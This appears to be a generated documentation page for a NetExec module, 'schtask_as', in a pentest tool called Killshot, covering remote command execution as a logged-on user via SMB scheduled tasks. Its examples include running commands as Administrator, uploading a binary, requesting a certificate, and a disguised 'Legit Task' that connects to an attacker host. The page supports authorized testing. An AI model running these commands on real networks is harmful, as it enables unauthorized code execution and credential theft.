# schtask_as

> **Status — Classified compatibility module:** Route: native-protocol. No independent live result retained.

## Synopsis

Remotely execute a scheduled task as a logged on user

## What it does

`schtask_as` is an installed NetExec compatibility module described by its official source as: Remotely execute a scheduled task as a logged on user. Its declared protocol surface is smb, and Killshot classifies its implementation route as `native-protocol`.

## Why and when to use it

Use `schtask_as` when that source-defined capability is the authorized objective and a stock module is preferable to recreating its protocol behavior. The `native-protocol` classification tells the operator whether Killshot can supply the connection objects and hooks the module actually uses.

## Prerequisites and permissions

Supply working smb authentication, satisfy the product/role/OS conditions stated by the module, and configure its source-declared options (beginning with: CMD            Command to execute). The installed metadata reports `requires_admin=not declared`; an undeclared value is not a promise that low privilege is sufficient.

## Successful output and artifacts

Successful `schtask_as` output is the module-specific result implied by “Remotely execute a scheduled task as a logged on user”, emitted through its declared hooks (`none`) and native operations (`module-defined`). Killshot does not turn a zero exit code into fabricated evidence; retained output must contain that meaningful result.

## Usage

```text
killshot smb TARGET -u USER [-p '[REDACTED]'|-H NTLM_HASH|-k] -M schtask_as [-o NAME=VALUE ...]
```

## Supported Protocols

smb

## Actions

`execute`

| Property | Value |
|---|---|
| Killshot route | `native-protocol` |
| Supported protocols from installed source | `smb` |
| Generic execution hooks | `none` |
| Native connection operations | `module-defined` |
| Requires admin | `not declared` |
| Upstream opsec-safe declaration | `not declared` |
| Installed source | `/usr/lib/python3/dist-packages/nxc/modules/schtask_as.py` |

## Module Options

```text
CMD            Command to execute
USER           User to execute command as
BINARY         OPTIONAL: Upload the binary to be executed by CMD
TASK           OPTIONAL: Set a name for the scheduled task name
FILE           OPTIONAL: Set a name for the command output file
LOCATION       OPTIONAL: Set a location for the command output file (e.g. 'C:\\Windows\\Temp\\')
SILENTCOMMAND  OPTIONAL: Do not retrieve output
CA             OPTIONAL: Set the Certificate Authority name to ask the certificate from (i.e: SERVER\\CA_NAME)
TEMPLATE       OPTIONAL: Set the name of the template to request a certificate from

Example:
-------
nxc smb <ip> -u <user> -p '[REDACTED]' -M schtask_as -o USER=Administrator CMD=whoami
nxc smb <ip> -u <user> -p '[REDACTED]' -M schtask_as -o USER=Administrator CMD='bin.exe --option' BINARY=bin.exe
nxc smb <ip> -u <user> -p '[REDACTED]' -M schtask_as -o USER=Administrator CMD='dir \\<attacker-ip>\pwn' TASK='Legit Task' SILENTCOMMAND='True'
nxc smb <ip> -u <user> -p '[REDACTED]' -M schtask_as -o USER=Administrator CMD=certreq CA='ADCS\whiteflag-ADCS-CA' TEMPLATE=User
```

## Enumerate before running

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M inventory execute
```

Module check: correlate `schtask_as` prerequisites with its documented target, privilege, service, and artifact requirements.

**Positive evidence:** OS/build, current user context, service availability, and an authorized execution route are established. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** Do not run `schtask_as` when its documented prerequisite evidence is absent. Also do not run when administrative execution is not authorized, service viability is unknown, or the host identity differs from scope.

## Examples

## Runnable compatibility command

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M schtask_as
```

## Evidence

- No module-named retained evidence file was found.

## Routing rule

Native LDAP, SMB, MSSQL, WMI, registry, share, coercion, and connection-object operations remain on the native protocol path. Provider-compatible hooks may use Killshot's execution boundary. A mixed module retains both behaviors.

## Prerequisites and cleanup

Read the module's installed option help before execution. Product-, role-, hardware-, OS-, or vulnerability-specific prerequisites remain mandatory. Mutating modules require a reversible authorized-lab plan; a zero exit code without the module's meaningful result is not a pass.
